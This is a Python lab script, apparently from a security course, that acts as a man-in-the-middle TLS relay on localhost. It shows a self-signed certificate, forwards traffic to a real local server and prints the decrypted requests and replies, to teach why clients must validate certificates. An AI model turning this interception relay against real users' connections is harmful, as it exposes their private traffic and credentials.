# attacker_relay.py: the attacker on the path, for Task 4 of Lecture 12.
#
#   python3 attacker_relay.py
#
# The attacker waits on 127.0.0.1:9462. To every client he shows HIS OWN certificate for localhost
# (attacker_cert.pem: he made it himself, no CA signed it). If the client accepts it, the attacker opens
# a second TLS connection to the real server B (port 8462), passes the request on and the answer back,
# and prints both in plain text. attacker_key.pem is a TEST KEY, published on GitHub: never use it for
# anything real. Only the standard library. Stop it with Ctrl+C.
#
# You do not need to read this file.

import os
import socket
import ssl
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
LISTEN_PORT = 9462
SERVER_PORT = 8462


def show(title, data):
    print("[attacker] " + title + ", " + str(len(data)) + " bytes, in plain text:")
    lines = data.decode(errors="replace").split("\r\n")
    for i in range(len(lines)):
        if lines[i] != "":
            print("      " + lines[i])


def handle(conn, server_context, client_context):
    try:
        tls_client = server_context.wrap_socket(conn, server_side=True)
    except (ssl.SSLError, OSError) as error:
        print("[attacker] the client refused my certificate: " + str(error).split("(")[0].strip())
        conn.close()
        return
    print("[attacker] the client accepted MY certificate")
    tls_client.settimeout(5.0)
    try:
        request = tls_client.recv(4096)
        show("client -> server", request)
        plain = socket.create_connection(("127.0.0.1", SERVER_PORT))
        tls_server = client_context.wrap_socket(plain, server_hostname="localhost")
        tls_server.sendall(request)
        answer = b""
        while True:
            part = tls_server.recv(4096)
            if len(part) == 0:
                break
            answer = answer + part
        tls_server.close()
        show("server -> client", answer)
        tls_client.sendall(answer)
    except (ssl.SSLError, OSError) as error:
        print("[attacker] the connection broke: " + str(error))
    tls_client.close()


def main():
    server_context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    server_context.load_cert_chain(os.path.join(HERE, "attacker_cert.pem"), os.path.join(HERE, "attacker_key.pem"))
    client_context = ssl.create_default_context(cafile=os.path.join(HERE, "ca.pem"))
    listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        listener.bind(("127.0.0.1", LISTEN_PORT))
    except OSError:
        print("port " + str(LISTEN_PORT) + " is busy: stop the program that uses it (Ctrl+C), then try again")
        sys.exit(1)
    listener.listen(5)
    listener.settimeout(1.0)     # wake up every second, so that Ctrl+C works on Windows too
    print("[attacker] waiting on 127.0.0.1:" + str(LISTEN_PORT) + " with my own certificate; the real server B is on port " + str(SERVER_PORT))
    try:
        while True:
            try:
                conn, addr = listener.accept()
            except socket.timeout:
                continue
            handle(conn, server_context, client_context)
    except KeyboardInterrupt:
        print("stopped")


main()
